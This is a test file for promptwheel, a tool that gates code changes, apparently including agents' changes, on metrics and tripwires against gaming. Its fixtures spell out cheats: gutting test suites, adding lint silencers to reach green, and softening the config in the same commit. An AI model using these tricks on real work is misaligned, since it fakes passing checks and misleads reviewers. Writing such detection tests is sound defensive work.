  r = run('--allow', 'registry-config-frozen: I want this'); assert.equal(r.code, 1, 'where packages come from keeps no way through but retiring its rule'); assert.equal(r.rep.mandates[0].name, 'registry-config-frozen');
  rmSync(d, { recursive: true, force: true });
});

// ---------------------- the newcomer's first cheat: gut the tests, metric stays flat
test('default init config: weakening the suite (flat metric) FAILS via tripwires', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-gut-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node --test"}}');
  writeFileSync(join(d, 'src.mjs'), 'export const add=(a,b)=>a+b;\n');
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test'; import assert from 'node:assert'; import {add} from './src.mjs';\ntest('a', () => assert.equal(add(1,2),3));\ntest('b', () => assert.equal(add(2,2),4));\n");
  assert.equal(pw(d, ['init']).code, 0);
  commitAll(d, 'base');
  // gut the suite: tests_pass stays 1 → 1, but assertions/test_count drop
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test';\ntest('trivial', () => {});\n");
  const r = pw(d, ['run', '--working', '--no-record']);
  assert.equal(r.code, 1, r.out);               // guarded tripwire regression, not a silent PASS
  assert.match(r.out, /FAIL/);
  rmSync(d, { recursive: true, force: true });
});

// ---------------------- config-level gamingThreshold flows through the gate
test('run --detect-gaming: gamingThreshold from config flips a half-retained win to GAMED', () => {
  const DONE = { name: 'done', cmd: 'grep -rho DONE . --include=*.js --include=*.mjs 2>/dev/null | wc -l', extract: 'number', direction: 'up', guard: true };
  const mk = (threshold) => {
    const d = tmpRepo([DONE]);
    if (threshold != null) {
      const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
      writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...cfg, gamingThreshold: threshold }));
    }
    writeFileSync(join(d, 'src.js'), '// start\n');
    writeFileSync(join(d, 'x.test.js'), '// tests\n');
    commitAll(d, 'base'); const base = rev(d);
    writeFileSync(join(d, 'src.js'), '// DONE\n');      // half the gain from source…
    writeFileSync(join(d, 'x.test.js'), '// DONE\n');   // …half from a test file
    commitAll(d, 'head');
    const r = pw(d, ['run', '--base', base, '--head', 'HEAD', '--detect-gaming', '--no-record']);
    rmSync(d, { recursive: true, force: true });
    return r;
  };
  assert.equal(mk(null).code, 0);                 // default 0.5: retained 0.5 → earned
  const r = mk(0.6);
  assert.equal(r.code, 2, r.out);                 // threshold 0.6: same change → GAMED
  assert.match(r.out, /GAMED/);
});

// ------------------------- corpus finding: the fake-green class (inert guard)
test('run: a guarded pass metric that never passes → INCONCLUSIVE (exit 3), never silent green', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'false', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'a.js'), '2\n'); commitAll(d, 'c1');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 3);                        // an inert guard verifies nothing, not a pass, not a regression
  assert.match(r.out, /INCONCLUSIVE/);
  assert.match(r.out, /"tests_pass" ran and failed before and after this change/);   // still names the specific broken guard
  assert.doesNotMatch(r.out, /never ran|build\/deps|promptwheel init/, 'a command that ran and failed gets no build advice');
  rmSync(d, { recursive: true, force: true });
});
test('run: the inert message says what happened: a command that could not run keeps the build/deps advice, in the terminal and in the PR comment', () => {
  const mk = (cmd) => {
    const d = tmpRepo([{ name: 'tests_pass', cmd, extract: 'exit', direction: 'pass', guard: true }]);
    writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
    writeFileSync(join(d, 'a.js'), '2\n'); commitAll(d, 'c1');
    const out = ['--no-record', '--json', '--markdown'].map((f) => pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', f]));
    rmSync(d, { recursive: true, force: true });
    for (const r of out) assert.equal(r.code, 3, r.out);
    return { human: out[0].out, rep: reportOf(out[1].out), md: out[2].out };
  };
  const missing = mk('pw-no-such-test-runner --all');           // exit 127: the shell found no such command
  // 0.8.27 (mcp-tools-dev's note, 8129ef45): the line that names what is missing is said, with the setup/linkDirs advice kept
  assert.match(missing.human, /"tests_pass" could not run here: [^\n]*pw-no-such-test-runner[^\n]*not found[^\n]*Install what it needs[^\n]*setup or linkDirs/);
  assert.equal(missing.rep.metrics[0].inert, true); assert.equal(missing.rep.metrics[0].ran, undefined);
  assert.match(missing.md, /it never runs/);
  const failing = mk('node -e "require(\'assert\').equal(1, 2)"');   // a test that plainly ran and failed
  assert.match(failing.human, /"tests_pass" ran and failed before and after this change/);
  assert.doesNotMatch(failing.human, /never ran|build\/deps/);
  assert.equal(failing.rep.metrics[0].inert, true); assert.equal(failing.rep.metrics[0].ran, 'both');
  assert.match(failing.md, /it fails before and after this change/); assert.doesNotMatch(failing.md, /never runs/);
  assert.equal(conformsToContract(failing.rep).ok, true);
});
test('run: a default run in a repo with no origin/main prints nothing from git', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'head');
  const r = spawnSync('node', [ENGINE, 'run'], { cwd: d, encoding: 'utf8' });   // no --base: origin/main, origin/master, main, master are tried
  assert.equal(r.status, 0, r.stdout + r.stderr);
  assert.match(r.stdout, /improved/);
  assert.equal(r.stderr, '', 'no "fatal: Not a valid object name" lines');
  rmSync(d, { recursive: true, force: true });
});
test('run: the hint on a protected path says how to accept it: --allow for a rule that takes it, a change of its own for one that does not', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-hint-'));
  execFileSync('git', ['init', '-q'], { cwd: d });
  execFileSync('git', ['config', 'user.email', 't@t'], { cwd: d }); execFileSync('git', ['config', 'user.name', 't'], { cwd: d });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x' }));
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); writeFileSync(join(d, '.github/workflows/x.yml'), 'on: push\n');
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0);
  commitAll(d, 'contract');
  const f = join(d, 'promptwheel.config.json');
  writeFileSync(f, JSON.stringify({ ...JSON.parse(readFileSync(f, 'utf8')), repeat: 2 }, null, 2)); commitAll(d, 'edit the contract');
  let r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /"contract-frozen" accepts a person's declared reason: promptwheel run --allow "<reason>"/);
  assert.doesNotMatch(r.out, /retire the mandate/, 'the config is the protected path: "retire it in the config" is no way out');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'more repeats']).code, 0);
  // a workflow change takes a reason too, since 0.8.10
  writeFileSync(join(d, '.github/workflows/x.yml'), 'on: [push, pull_request]\n');
  commitAll(d, 'edit a workflow');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /"workflows-frozen" accepts a person's declared reason: promptwheel run --allow "<reason>"/);
  assert.doesNotMatch(r.out, /retire the mandate/);
  // a NEW workflow file is also a change to the repo's shape, so its reason names both, and the hint gives the line
  writeFileSync(join(d, '.github/workflows/y.yml'), 'on: workflow_dispatch\n');
  commitAll(d, 'add a workflow');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /"workflows-frozen" accepts a person's declared reason: promptwheel run --allow "lock_drift, workflows-frozen: <reason>"/);
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'a manual job']).code, 1, 'one reason, one thing');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'lock_drift, workflows-frozen: a manual job']).code, 0);
  // where packages come from does not
  writeFileSync(join(d, '.npmrc'), 'registry=https://example.invalid/\n');
  commitAll(d, 'point at another registry');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /a mandate is a hard rule; if the change is truly intended, retire the mandate/);
  assert.doesNotMatch(r.out, /accepts a person's declared reason/);
  rmSync(d, { recursive: true, force: true });
});

test('run: an inert guard does NOT bury a real improvement elsewhere (keep the win + warn)', () => {
  const d = tmpRepo([
    { name: 'brokenguard', cmd: 'false',          extract: 'exit',   direction: 'pass', guard: true },   // inert: 0 at both refs
    { name: 'score',       cmd: 'cat score.txt',  extract: 'number', direction: 'up',   guard: true },
  ]);
  writeFileSync(join(d, 'score.txt'), '1\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'score.txt'), '9\n'); commitAll(d, 'improve');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 0);                            // a real, measured win must NOT be discarded as inconclusive
  assert.match(r.out, /VERDICT: PASS/);
  assert.match(r.out, /"brokenguard" ran and failed before and after/);  // the inert guard is still surfaced as a warning
  rmSync(d, { recursive: true, force: true });
});

test('antihack tripwires exclude generated dirs, no artifact-drift false fire', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-artifact-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"true"}}');
  mkdirSync(join(d, 'src'));  writeFileSync(join(d, 'src', 'a.js'), 'assert(1)\n');                              // 1 real tracked assertion
  mkdirSync(join(d, 'dist')); writeFileSync(join(d, 'dist', 'a.js'), 'assert(2)\nassert(3)\nassert(4)\n');       // 3 in a BUILD dir the tests generate
  assert.equal(pw(d, ['init', '--preset', 'antihack']).code, 0);
  commitAll(d, 'base');
  const r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record', '--json']);
  const a = JSON.parse(r.out).metrics.find((m) => m.name === 'assertions');
  assert.ok(a.before <= 1, `assertions must exclude dist/ (counted ${a.before}, expected the 1 tracked-source assert only)`);
  rmSync(d, { recursive: true, force: true });
});

// ------------------- generalized measurement env: linkDirs + env({wt}) + per-ref setup
test('measure env: linkDirs symlink + env ({wt} substituted) + setup all reach the worktree', () => {
  const d = tmpRepo([{ name: 'x', cmd: 'true', extract: 'exit', direction: 'pass', guard: false }]);
  mkdirSync(join(d, 'deps')); writeFileSync(join(d, 'deps', 'marker.txt'), '5\n'); // uncommitted dep dir, must be symlinked in
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({
    linkNodeModules: false,
    linkDirs: ['deps'],
    env: { STAMP: '7', WT: '{wt}' },
    setup: 'echo $STAMP > built.txt; [ -d "$WT/deps" ] && echo 1 > wtok.txt',
    metrics: [
      { name: 'dep',   cmd: 'cat deps/marker.txt', extract: 'number', direction: 'up', guard: false },
      { name: 'built', cmd: 'cat built.txt',        extract: 'number', direction: 'up', guard: false },
      { name: 'wtok',  cmd: 'cat wtok.txt',         extract: 'number', direction: 'up', guard: false },
    ],
  }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'a.js'), '2\n'); commitAll(d, 'head');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  const after = (n) => JSON.parse(r.out).metrics.find((m) => m.name === n).after;
  assert.equal(after('dep'), 5);    // linkDirs symlinked deps/ into the worktree
  assert.equal(after('built'), 7);  // setup ran in the worktree; env STAMP reached it
  assert.equal(after('wtok'), 1);   // {wt} was substituted to the real worktree path
  rmSync(d, { recursive: true, force: true });
});

test('init: a Python stack auto-writes venv linkDirs + PYTHONPATH (so tests_pass is not structurally inert)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-pyinit-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'pyproject.toml'), '[project]\nname = "x"\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.deepEqual(cfg.linkDirs, ['.venv']);
  assert.match(cfg.env.PYTHONPATH, /\{wt\}/);
  // no install step: the venv is linked into each clean copy, so `pip install -e .` there re-pointed the developer's
  // own editable install at a folder the check then deleted (6 of 8 real repos could no longer import their package)
  assert.equal(cfg.setup, undefined, 'init writes no setup for a Python repo');
  rmSync(d, { recursive: true, force: true });
});
// The setup `init` wrote for Python until 0.8.7 ran pip in each clean copy against the linked venv. A config that
// still holds that exact line must not run it. A stand-in pip on PATH says whether it was called.
test('a config that still holds the old Python setup line does not run pip against the linked venv; another setup still runs', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-pysetup-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  const bin = mkdtempSync(join(tmpdir(), 'pw-pybin-')), mark = join(bin, 'called');
  writeFileSync(join(bin, 'pip'), `#!/bin/sh\necho "$@" >> "${mark}"\n`, { mode: 0o755 });
  const cfg = (setup) => writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, linkDirs: ['.venv'], env: { PYTHONPATH: '{wt}/src:{wt}' }, setup, metrics: [{ name: 'tests_pass', cmd: 'true', extract: 'exit', direction: 'pass', guard: true }] }));
  cfg('pip install -e . --quiet 2>/dev/null || true');
  writeFileSync(join(d, 'pyproject.toml'), '[project]\nname = "x"\n'); writeFileSync(join(d, '.gitignore'), '.promptwheel/\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'note.txt'), 'x'); commitAll(d, 'a change');
  const run = () => { try { return execFileSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json'], { cwd: d, encoding: 'utf8', env: { ...process.env, PATH: `${bin}:${process.env.PATH}` } }); } catch (e) { return `${e.stdout || ''}${e.stderr || ''}`; } };
  assert.equal(reportOf(run()).verdict, 'pass');
  assert.equal(existsSync(mark), false, 'the old line is left alone: pip was not run');
  // a setup the person wrote is theirs and still runs
  cfg('pip install -e . --no-deps'); commitAll(d, 'my own setup'); writeFileSync(join(d, 'note.txt'), 'y'); commitAll(d, 'another change');
  run();
  assert.equal(existsSync(mark), true, 'any other setup command runs as written');
  rmSync(d, { recursive: true, force: true }); rmSync(bin, { recursive: true, force: true });
});

test('init: package.json WITHOUT a test script gets the self-describing placeholder', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-nots-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), '{"name":"x"}');   // no scripts.test
  writeFileSync(join(d, 'a.js'), '1\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.match(cfg.metrics.find((m) => m.name === 'tests_pass').cmd, /set your test command/);
  rmSync(d, { recursive: true, force: true });
});

// ------------------------- corpus finding: suppression tripwire must cover go + rust
test('suppressions tripwire counts //nolint (go) and #![allow] (rust) too', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-sup-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'a.go'), 'package a\n//nolint:all\n');
  writeFileSync(join(d, 'b.rs'), '#![allow(dead_code)]\n');
  writeFileSync(join(d, 'c.js'), '// eslint-disable-next-line\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cmd = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'))
    .metrics.find((m) => m.name === 'suppressions').cmd;
  const n = execFileSync('bash', ['-c', cmd], { cwd: d, encoding: 'utf8' }).trim();
  assert.equal(n, '3');
  rmSync(d, { recursive: true, force: true });
});

test('skipped-tests tripwire: a call to exit( is not a skipped test (contract-replay 2026-11-12: micromark read 400 "skips", every one an effects.exit( call, and a commit that added one was sent back)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-xit-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'a.js'), 'effects.exit(type)\nprocess.exit(1)\nif (bad) { exit(2) }\n');
  writeFileSync(join(d, 'b.py'), 'import sys\nsys.exit(0)\n');
  writeFileSync(join(d, 'c.test.js'), "xit('later', () => {})\nit.skip('also later', () => {})\ndescribe.only('this one', () => {})\n  xit ('spaced', () => {})\n");
  writeFileSync(join(d, 'd_test.py'), '@pytest.mark.skip\ndef test_x(): pass\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cmd = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'skipped_tests').cmd;
  assert.equal(execFileSync('bash', ['-c', cmd], { cwd: d, encoding: 'utf8' }).trim(), '5', 'two xit, one .skip, one .only, one pytest skip; none of the four exit( calls');
  rmSync(d, { recursive: true, force: true });
});

test('skipped-tests tripwire: node:test\'s { skip } and { todo } options on a test call are skips; a query\'s { skip: n } and { skip: false } are not (dogfood-probes, 2026-12-16: a { skip: true } passed sawbuck\'s own contract)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-skipopt-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'a.test.mjs'), [
    "import { test, describe } from 'node:test';",
    "test('a', { skip: true }, () => {});",                                              // 1
    "test('b (two)', { timeout: 5000, skip: process.platform === 'win32' }, () => {});", // 2: another key first, parentheses in the name
    "describe('c', { todo: 'later' }, () => {});",                                       // 3
    "t.test('d', {skip:'why'}, () => {});",                                              // 4: tap's t.test, no spaces
    "test('e', { skip: false }, () => {});",                                             // not a skip
    "test('f', () => { const r = query({ skip: 5 }); });",                               // a query's skip in a test's body
    "test('g', () => {});",
  ].join('\n') + '\n');
  writeFileSync(join(d, 'app.js'), 'const rows = db.user.findMany({ skip: 10, take: 5 });\nconst opts = { skip: true };\n');   // app code: no test call
  writeFileSync(join(d, 'x.py'), "test('a', { skip: True })\n");   // not JavaScript
  assert.equal(pw(d, ['init']).code, 0);
  const cmd = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'skipped_tests').cmd;
  assert.equal(execFileSync('bash', ['-c', cmd], { cwd: d, encoding: 'utf8' }).trim(), '4', 'a, b, c and d; not e, f, the app code or the Python file');
  rmSync(d, { recursive: true, force: true });
});

test('default init config: one more lint silencer is a note, not a send-back (contract-replay 2026-11-12: 13 of 17 count send-backs on real commits were a person adding eslint-disable, #[allow] or //nolint in ordinary work); a gutted suite still fails', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-note-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node --test"}}');
  writeFileSync(join(d, 'src.mjs'), 'export const add=(a,b)=>a+b;\n');
  const TESTS = "import {test} from 'node:test'; import assert from 'node:assert'; import {add} from './src.mjs';\ntest('a', () => assert.equal(add(1,2),3));\ntest('b', () => assert.equal(add(2,2),4));\n";
  writeFileSync(join(d, 'x.test.mjs'), TESTS);
  assert.equal(pw(d, ['init']).code, 0);
  const sup = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'suppressions');
  assert.equal(sup.report, 'no-win', 'init writes the silencer count as a note for a change that wins nothing');
  assert.equal(sup.guard, true, 'still a guard by kind, so a later edit that turns it off is seen');
  commitAll(d, 'base');
  // ordinary work: one more test, with the lint silencer the repo's own style asks for
  writeFileSync(join(d, 'x.test.mjs'), TESTS + "test('c', async () => { for (const n of [1, 2]) { await null; assert.equal(add(n, 0), n); } }); // eslint-disable-line no-await-in-loop\n");
  commitAll(d, 'one more test');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']);
  assert.equal(r.code, 0, r.out);
  const rep = reportOf(r.out);
  assert.equal(rep.verdict, 'pass');
  const m = rep.metrics.find((x) => x.name === 'suppressions');
  assert.equal(m.status, 'regressed'); assert.equal(m.noted, true, 'shown as a note');
  // the same repo with the suite gutted still fails: the other three counts stay guards
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test';\ntest('trivial', () => {});\n");
  commitAll(d, 'gut');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto']).code, 1);
  rmSync(d, { recursive: true, force: true });
});

// The cheat the silencer count exists for: the check is red on a lint error, and the change silences the rule to get to
// green. A plain note would wave it through, because the silencer is in a source file and so "survives" the source-only
// re-run. On 340 real commits a silencer never arrived with anything getting better (17 of 17), so the rule is: a note
// when nothing else got better in the same change, sent back when something did.
test('default init config: a lint silencer that arrives with a green it could have bought is still sent back; the same line with nothing won is a note', () => {
  const LINT = "const bad = require('fs').readFileSync('src.js', 'utf8').split('\\n').filter((l) => /\\bvar\\b/.test(l) && !/eslint-disable/.test(l)); process.exit(bad.length ? 1 : 0);\n";
  const mk = (src) => {
    const d = mkdtempSync(join(tmpdir(), 'pw-nowin-'));
    const g = (a) => execFileSync('git', a, { cwd: d });
    g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
    writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
    writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node lint.js"}}');
    writeFileSync(join(d, 'lint.js'), LINT); writeFileSync(join(d, 'src.js'), src);
    assert.equal(pw(d, ['init']).code, 0);
    assert.equal(JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'suppressions').report, 'no-win');
    commitAll(d, 'base'); return d;
  };
  const run = (d) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']); return { code: r.code, rep: reportOf(r.out) }; };
  // red on a lint error; the change silences it
  let d = mk('var x = 1;\nmodule.exports = x;\n');
  writeFileSync(join(d, 'src.js'), 'var x = 1; // eslint-disable-line no-var\nmodule.exports = x;\n'); commitAll(d, 'make it green');
  let r = run(d);
  assert.equal(r.rep.metrics.find((m) => m.name === 'tests_pass').status, 'improved');
  assert.notEqual(r.code, 0, JSON.stringify(r.rep.metrics)); assert.notEqual(r.rep.verdict, 'pass');
  const sup = r.rep.metrics.find((m) => m.name === 'suppressions'); assert.equal(sup.ok, false); assert.notEqual(sup.noted, true);
  // the real fix for the same red is earned
  d = mk('var x = 1;\nmodule.exports = x;\n');
  writeFileSync(join(d, 'src.js'), 'const x = 1;\nmodule.exports = x;\n'); commitAll(d, 'fix');
  r = run(d); assert.equal(r.rep.verdict, 'pass');
  // green before and after: the same silencer on a new line buys nothing, so it is a note
  d = mk('const x = 1;\nmodule.exports = x;\n');
  writeFileSync(join(d, 'src.js'), 'const x = 1;\nvar y = 2; // eslint-disable-line no-var\nmodule.exports = x + y;\n'); commitAll(d, 'more code');
  r = run(d); assert.equal(r.code, 0, JSON.stringify(r.rep.metrics)); assert.equal(r.rep.metrics.find((m) => m.name === 'suppressions').noted, true);
  // turning the conditional note into an unconditional one in the same change as the cheat does not help
  d = mk('var x = 1;\nmodule.exports = x;\n');
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  writeFileSync(f, JSON.stringify({ ...c, metrics: c.metrics.map((m) => (m.name === 'suppressions' ? { ...m, report: true } : m)) }, null, 2));
  writeFileSync(join(d, 'src.js'), 'var x = 1; // eslint-disable-line no-var\nmodule.exports = x;\n'); commitAll(d, 'make it green, and soften the count');
  r = run(d); assert.notEqual(r.rep.verdict, 'pass', JSON.stringify(r.rep.gate));
});

test('a change that turns a blocking count into a note and guts the suite in the same commit is not a pass (the README says a note is still a guard to the integrity check)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-note2-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node --test"}}');
  writeFileSync(join(d, 'src.mjs'), 'export const add=(a,b)=>a+b;\n');
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test'; import assert from 'node:assert'; import {add} from './src.mjs';\ntest('a', () => assert.equal(add(1,2),3));\ntest('b', () => assert.equal(add(2,2),4));\n");
  assert.equal(pw(d, ['init']).code, 0);
  commitAll(d, 'base');
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  writeFileSync(f, JSON.stringify({ ...c, metrics: c.metrics.map((m) => (['assertions', 'test_count'].includes(m.name) ? { ...m, report: true } : m)) }, null, 2));
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test';\ntest('trivial', () => {});\n");
  commitAll(d, 'notes, and a gutted suite');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']);
  assert.notEqual(r.code, 0, r.out);
  assert.notEqual(reportOf(r.out).verdict, 'pass');
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------- self-heal: orphaned worktrees from a crashed run
// mirrors the engine's owner tag: sha1 of the repo's real path, first 8 hex chars
test('a read-only system temp folder (a sandboxed agent, a locked-down runner) does not stop the gate: it measures inside .git', () => {
  const ro = mkdtempSync(join(tmpdir(), 'pw-ro-')); chmodSync(ro, 0o555);
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'a.js'), '// TODO one\n'); commitAll(d, 'base'); writeFileSync(join(d, 'a.js'), '// done\n'); commitAll(d, 'fix');
  const before = execFileSync('git', ['status', '--porcelain'], { cwd: d, encoding: 'utf8' }).trim();
  try {
    const r = pwTmp(ro, d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
    assert.ok(!/EROFS|EACCES|mkdtemp|cannot write/.test(r.out), r.out); assert.match(r.out, /todos/, 'it measured');
    assert.ok(existsSync(join(d, '.git', 'promptwheel-tmp')), 'the clean copies went under .git');
    assert.equal(execFileSync('git', ['status', '--porcelain'], { cwd: d, encoding: 'utf8' }).trim(), before, 'git status shows nothing new');
  } finally { chmodSync(ro, 0o755); rmSync(ro, { recursive: true, force: true }); rmSync(d, { recursive: true, force: true }); }
});
test('a sandboxed shell where both the temp folder and .git are read-only gets one plain sentence, not a stack', () => {
  const ro = mkdtempSync(join(tmpdir(), 'pw-ro2-')); chmodSync(ro, 0o555);
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'a.js'), '// TODO one\n'); commitAll(d, 'base'); writeFileSync(join(d, 'a.js'), '// done\n'); commitAll(d, 'fix'); const gd = join(d, '.git'); const pt = join(gd, 'promptwheel-tmp'); mkdirSync(pt); chmodSync(pt, 0o555);
  try { const r = pwTmp(ro, d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']); assert.match(r.out, /this shell cannot write a temp folder or \.git/); assert.ok(!/at mkdtempSync/.test(r.out), 'no stack'); }
  finally { chmodSync(ro, 0o755); chmodSync(pt, 0o755); rmSync(ro, { recursive: true, force: true }); rmSync(d, { recursive: true, force: true }); }
});
test('self-heal: a stale /tmp worktree from a crashed run is cleaned on the next run; an untagged dir is never removed', () => {
  const tmp = mkdtempSync(join(tmpdir(), 'pw-heal-'));
  const d = tmpRepo([TODOS]);
  const mine = join(tmp, `promptwheel-${ownerTag(d)}-ORPHAN`);
  const legacy = join(tmp, 'promptwheel-ORPHAN');   // untagged: nothing says this engine made it
  for (const p of [mine, legacy]) mkdirSync(p);
  const old = new Date(Date.now() - 7200_000);     // 2h old: safely an orphan of THIS repo, not a live run
  utimesSync(mine, old, old);
  const day = new Date(Date.now() - 90_000_000);   // 25h old
  utimesSync(legacy, day, day);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  pwTmp(tmp, d, ['run', '--working', '--no-record']);       // any gate triggers selfHeal first
  assert.equal(existsSync(mine), false);            // this repo's abandoned checkout was removed
  assert.equal(existsSync(legacy), true);           // an untagged name is never removed, at any age
  for (const p of [tmp, d]) rmSync(p, { recursive: true, force: true });
});
test('self-heal: another repo\'s checkout survives for a day (mid-measurement for all we know), then is pruned as an orphan', () => {
  const tmp = mkdtempSync(join(tmpdir(), 'pw-heal-'));
  const d = tmpRepo([TODOS]);
  const other = join(tmp, 'promptwheel-0badc0de-OTHER1');    // some other repo, 2h old: maybe still measuring
  const stale = join(tmp, 'promptwheel-0badc0de-STALE1');    // the same tag, 25h old: a repo that was deleted or moved left it behind
  for (const p of [other, stale]) mkdirSync(p);
  const old = new Date(Date.now() - 7200_000);
  utimesSync(other, old, old);
  const day = new Date(Date.now() - 90_000_000);
  utimesSync(stale, day, day);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  pwTmp(tmp, d, ['run', '--working', '--no-record']);
